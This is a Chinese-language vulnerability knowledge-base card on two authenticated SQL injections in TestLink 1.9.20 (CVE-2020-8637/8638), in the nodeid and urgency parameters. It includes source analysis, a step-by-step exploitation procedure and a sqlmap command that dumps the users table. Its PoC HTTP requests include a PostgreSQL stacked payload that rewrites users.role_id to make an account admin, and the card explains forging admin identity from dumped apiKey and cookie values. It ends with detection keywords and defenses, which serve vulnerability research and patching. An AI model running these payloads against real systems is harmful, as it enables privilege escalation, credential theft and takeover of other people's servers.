---
id: web-generic-sqli-testlink-nodeid-urgency-stacked-admin-takeover
title: TestLink 认证后 SQL 注入（dragdroptreenodes 的 nodeid 与 planUrgency 的 urgency）：PostgreSQL 堆叠注入改 users.role_id 提权，MySQL 下 sqlmap dump apiKey 伪造管理员
type: scenario
domain: web
path: web/generic/sqli
technique: testlink-nodeid-urgency-sqli-stacked-role-escalation
tags:
- php
- testlink
- sqli
- stacked-queries
- privilege-escalation
- authenticated
- sqlmap
- postgresql
cve:
- CVE-2020-8637
- CVE-2020-8638
severity: high
confidence: medium
affected_versions: TestLink 1.9.20（原文分析版本，对应 CVE-2020-8637/CVE-2020-8638）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1187
  verified_at: '2026-12-13T20:25:47+08:00'
  notes: 已对照原文全文与图03核验：dragdroptreenodes nodeid 经 change_parent 拼 WHERE id={node_id}、planUrgency urgency 拼 SET urgency={urgency} 两处源码与原文一致，CVE-2020-8637/8638 对应正确；图03给出 PostgreSQL 堆叠 payload nodeid=47; update users set role_id=8 where login=user;-- 与 role id 8=admin，卡片如实引用；MySQL 段 sqlmap dump apiKey/cookie 伪造 admin 与原文一致。未验证点：未复跑；原文未给出 MySQL 下伪造 admin 的实际回显。
url: /docs/web/generic/sqli/web-generic-sqli-testlink-nodeid-urgency-stacked-admin-takeover/
draft: false
kb_aliases:
- CVE-2020-8637
- CVE-2020-8638
- TestLink SQL 注入
- nodeid 注入 dragdroptreenodes
- urgency 注入 planUrgency
- 堆叠注入改 role_id 提权
---

## 一句话结论

TestLink 1.9.20 有两处认证后 SQL 注入：`lib/ajax/dragdroptreenodes.php` 的 `nodeid` 经 `init_args` 原样进入 `tree::change_parent` 的 `WHERE id = {$node_id}`（数组场景走 `implode` 同样不转义），`lib/plan/planUrgency.php` 的 `urgency` 原样进入 `setTestUrgency` 的 `SET urgency={$urgency}`；携带合法会话即可用 sqlmap dump users 表，在 PostgreSQL 上更可用堆叠注入执行任意 SQL——例如 `nodeid=47; update users set role_id='8' where login='user';--`（role id 8 为 admin）直接把普通账号提为管理员，MySQL 虽不能堆叠，但 users 表中的 apiKey 与 cookie 明文存储可用于伪造管理员身份。

## 原理

- **注入点一（nodeid）**：`dragdroptreenodes.php::init_args` 从 `$_REQUEST` 取 `nodeid`，`doAction=changeParent` 时调用 `tree::change_parent($node_id,$parent_id)`；`change_parent` 对数组用 `implode(",",$node_id)` 拼 `WHERE id IN ($id_list)`，对标量直接拼 `WHERE id = {$node_id}`，均无整型转换（对比 `parent_id` 走了 `prepare_int`）。
- **注入点二（urgency）**：`planUrgency.php` 直接 `$args->urgency_tc = $_REQUEST['urgency']`，`testPlanUrgency::setTestUrgency` 把 `$urgency` 拼进 `SET urgency={$urgency}`，同样无参数化。
- **认证门槛**：两处均需有效 TestLink 会话（`PHPSESSID` 与 `TESTLINK_USER_AUTH_COOKIE` 等 Cookie），对应测试管理系统的登录用户；低权测试人员账号即可。
- **为什么能提权**：TestLink 的权限模型把 `users.role_id` 映射到角色表（`testlink_create_default_data.sql` 中 id=8 即 admin）；PostgreSQL 的 PDO/mysqli 场景允许分号堆叠多条语句，因此在注入点后追加 `; update users set role_id='8' where login='<自己>';--` 即可更新自己的角色为管理员，登录态刷新后获得管理权限。
- **MySQL 下的替代危害**：MySQL 不支持堆叠多语句，但可用 sqlmap `--dump -D testlink -T users` 导出用户表；密码为 bcrypt 不可逆，然而 `apiKey` 与 cookie 以明文存储/传递，攻击者可拿它们伪造管理员身份发起请求。
- **为什么是“认证后”仍危险**：TestLink 常以默认口令/弱口令存在（另有默认 admin/admin 与未清理 install 目录问题），低权账号易得；拿到账号后即从“可登录”升级到“域内测试数据全量泄露 + 管理员接管”。

## 触发条件

- 目标为 TestLink 1.9.20（原文分析版本，CVE-2020-8637 / CVE-2020-8638）。
- 攻击者持有有效登录会话（任意可访问这两个功能的账号，或通过默认/弱口令获得）。
- 数据库为 PostgreSQL 时可直接堆叠注入改角色/任意 SQL；MySQL 时以 dump/盲注为主。
- 目标未升级到修复版本、未对参数做整型化/参数化。

## 利用步骤

1. 登录 TestLink 获取会话 Cookie（`PHPSESSID`、`TESTLINK_USER_AUTH_COOKIE`）。
2. 对 `dragdroptreenodes.php` 的 `nodeid` 注入点用 sqlmap 验证并 dump：
   ```bash
   python sqlmap.py -u 'http://target/lib/ajax/dragdroptreenodes.php' \
     --data='doAction=changeParent&oldparentid=41&newparentid=41&nodelist=47%2C45&nodeorder=0&nodeid=47' \
     -p nodeid \
     --cookie='PHPSESSID=<SESSION>; TESTLINK1920TESTLINK_USER_AUTH_COOKIE=<AUTH>' \
     --dump -D testlink -T users
   ```
3. PostgreSQL 目标：提交堆叠 payload 把自己的 `role_id` 改为 8（admin）：
   ```text
   POST /lib/ajax/dragdroptreenodes.php
   doAction=changeParent&newparentid=41&nodeid=47; update users set role_id='8' where login='user';--
   ```
   刷新登录后账号即为管理员；同理可改任意表数据。
4. MySQL 目标：从 users 表取 `apiKey`/cookie 值，替换请求中的登录标识伪造管理员身份；或继续用 sqlmap 盲注取其他表。
5. 也可对 `planUrgency.php` 的 `urgency` 注入点重复上述过程（该处同样直接拼接，可作为备用注入点）。

## PoC

```http
POST /lib/ajax/dragdroptreenodes.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<SESSION>; TESTLINK1920TESTLINK_USER_AUTH_COOKIE=<AUTH>
Content-Type: application/x-www-form-urlencoded

doAction=changeParent&oldparentid=41&newparentid=41&nodelist=47%2C45&nodeorder=0&nodeid=47; update users set role_id='8' where login='user';--
```

```http
POST /lib/plan/planUrgency.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<SESSION>; TESTLINK1920TESTLINK_USER_AUTH_COOKIE=<AUTH>
Content-Type: application/x-www-form-urlencoded

urgency=1 where 1=1--
```

说明：原文给出 sqlmap 命令与源码分析，PostgreSQL 堆叠提权 payload（`nodeid=47; update users set role_id='8' where login='user';--`，role_id=8 为 admin）取自原文引用的分析文章截图；未在本库复跑回显。

## 变体与关联

- 变体：`nodeid` 传数组（`nodeid[]=...`）时走 `implode` 路径，同样可注入，可绕过只检查标量参数的防护。
- 变体：MySQL 下改用时间盲注/UNION 读取 `users.apiKey`、`users.cookie` 等明文凭据后伪造管理员。
- 关联：[[web-generic-auth-testlink-default-admin-install-dir-reinstall]]（默认 admin/admin 与未清理 install 目录，常作为获取登录会话的前置入口）；本波同文章的 [[web-generic-file-upload-testlink-keywords-importtype-webshell]]（认证后文件上传 RCE，可与本卡组成完整攻击链）。
- 边界：数据库类型决定堆叠是否可用（PostgreSQL 可、MySQL 不可）；目标升级修复版本或对参数显式整型化后失效；会话需要具备访问对应接口的最低权限。

## 检测与防御

- 检测：请求参数 `nodeid`/`urgency` 中出现 `;`、`--`、`update`、`select` 等关键字或非数字内容；短时间内同一会话对 `dragdroptreenodes.php`/`planUrgency.php` 的高频请求（sqlmap 特征 UA/载荷）；`users` 表角色字段异常变更与管理员登录突增。
- 防御：升级修复版本；所有进入 SQL 的参数显式整型化（`prepare_int`/参数化查询），数组参数逐元素转换；对 `role_id` 等敏感字段做审计与变更告警；强制强口令并删除/禁用默认账号，清理 install 目录；部署 WAF 对堆叠注入关键字做检测（但不能替代参数化）。
